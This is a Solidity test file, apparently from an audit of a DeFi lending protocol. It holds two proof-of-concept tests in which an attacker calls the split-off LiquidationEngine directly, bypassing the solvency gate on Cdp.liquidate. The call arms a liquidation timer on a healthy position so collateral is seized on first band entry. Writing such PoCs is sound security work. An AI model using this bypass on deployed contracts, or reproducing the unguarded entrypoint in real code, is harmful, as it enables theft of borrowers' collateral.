// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {RealWiringFixture} from "../RealWiringFixture.sol";
import {Cdp} from "../../contracts/Cdp.sol";
import {LiquidationEngine} from "../../contracts/LiquidationEngine.sol";
import {LiqQueue} from "../../contracts/LiqQueue.sol";
import {LiquidationEscrow} from "../../contracts/LiquidationEscrow.sol";

/// @notice change-control N12 (owner ruling 2026-09-17): a split-off contract
///         inherits the ORIGINAL contract's authorization. In Rust `liquidate`
///         is a CDP entrypoint with the solvency check in front
///         (`liquidations.rs:128-130`) and the liquidation steps are reply
///         handlers. The port made `LiquidationEngine` its own contract and
///         left the solvency gate behind on `Cdp.liquidate`.
///
///         PRE-FIX PoC FORM — these tests PASS on the defect: they assert that
///         an arbitrary caller CAN drive the engine around `Cdp.liquidate`'s
///         solvency gate. REAL wiring (real Cdp / Debt / Collateral / engine /
///         LiqQueue / escrow), no mock view.
///
///         N10 attacker direction: the attacker wants the borrower's 8h delay
///         window to START EARLY (while healthy), so that when the position
///         later enters the band the timer already reads expired and the
///         first in-band `Cdp.liquidate` seizes at the auction fee instead of
///         arming a fresh window.
contract N12EngineCallerGateTest is RealWiringFixture {
    address internal constant ATTACKER = address(0xBAD);
    address internal constant KEEPER = address(0x4444);
    address internal constant BIDDER = address(0x5555);

    /// @dev Same wiring as `N1CdpThresholdToDelayTest._wireRealEngine`
    ///      (mirrors script/DeployFullSystem.s.sol): Cdp is positionView +
    ///      feeExtractor + badDebtSink; a REAL LiqQueue (+escrow) with a
    ///      seeded bid gives the cascade repayment depth.
    function _wireRealEngine() internal returns (LiqQueue q) {
        LiquidationEscrow esc = new LiquidationEscrow(IERC20(address(cdt)), address(this));
        LiqQueue.Config memory qcfg = LiqQueue.Config({
            positionsContract: address(0),
            osmosisProxyContract: address(0),
            waitingPeriod: 1 days,
            bidAsset: IERC20(address(0)),
            minimumBid: 1_000,
            maximumWaitingBids: 4
        });
        q = new LiqQueue(OWNER, GOV, IERC20(address(cdt)), qcfg, address(esc));
        esc.setQueue(address(q));

        vm.startPrank(OWNER);
        q.initialize(address(engine));
        q.addQueue(WETH, 3, 1_000_000e18, IERC20(address(wethToken)));
        engine.initialize(
            address(cdp), // badDebtSink
            address(0), // debtAuction
            address(cdp), // feeExtractor
            address(q), // liqQueue
            address(cdp), // positionView
            OWNER, // protocolFeeRecipient
            address(0) // transmuterAssign
        );
        engine.setCdtToken(IERC20(address(cdt)));
        engine.setCollateralToken(WETH, IERC20(address(wethToken)));
        cdt.grantRole(cdt.BURNER_ROLE(), address(q));
        cdt.grantRole(cdt.BURNER_ROLE(), address(esc));
        cdt.mint(BIDDER, 10_000e18);
        vm.stopPrank();
        vm.startPrank(BIDDER);
        cdt.approve(address(esc), 10_000e18);
        q.submitBid(WETH, 1, 10_000e18, address(0));
        vm.stopPrank();
    }

    /// @notice PoC 1: HEALTHY position (75% LTV, max 80%). The original
    ///         entrypoint refuses; the split-off engine does not.
    function test_N12_PoC_arbitraryCaller_armsTimerOnHealthyPosition() public {
        _wireRealEngine();
        uint256 pid = _openBorrow(ALICE, 10e18, 15_000e18);

        // The precondition in front of the ORIGINAL entrypoint holds.
        vm.prank(ATTACKER);
        vm.expectRevert(Cdp.InsolventAfterAction.selector);
        cdp.liquidate(pid, ALICE);
        assertFalse(engine.isTimerActive(pid, ALICE), "precondition: no timer");

        // Walk around it: drive the split-off piece directly.
        vm.prank(ATTACKER);
        engine.liquidate(pid, ALICE);
        assertTrue(engine.isTimerActive(pid, ALICE), "EXPLOIT: delay timer armed on a HEALTHY position");
    }

    /// @notice PoC 2: the consequence. Timer armed while healthy; 8h later the
    ///         position enters the band for the FIRST time; the first in-band
    ///         `Cdp.liquidate` classifies DelayExpired and SEIZES — the
    ///         borrower never got their window. (Control without the attacker:
    ///         `test_N1_TimerOnly_DoesNotTouchPosition` — same fixture, same
    ///         price, first in-band call arms a timer and touches nothing.)
    function test_N12_PoC_preConsumedWindow_seizesOnFirstBandEntry() public {
        _wireRealEngine();
        uint256 pid = _openBorrow(ALICE, 10e18, 15_000e18);

        vm.prank(ATTACKER);
        engine.liquidate(pid, ALICE); // healthy; arms the timer

        // ONE skip only (via_ir warp folding — RealWiringFixture.sol:462).
        skip(8 hours + 1);
        oracle.setPrice(WETH, 1850e18); // LTV 81.08% — inside (80%, 83.2%]

        uint256 debtBefore = cdp.positionDebt(pid);
        vm.prank(KEEPER);
        cdp.liquidate(pid, ALICE);

        (, uint256[] memory amts,,,,,,,) = cdp.positionCollateral(pid, ALICE);
        assertLt(amts[0], 10e18, "EXPLOIT: collateral seized on FIRST band entry, no window");
        assertLt(cdp.positionDebt(pid), debtBefore, "EXPLOIT: debt repaid by seizure");
    }
}
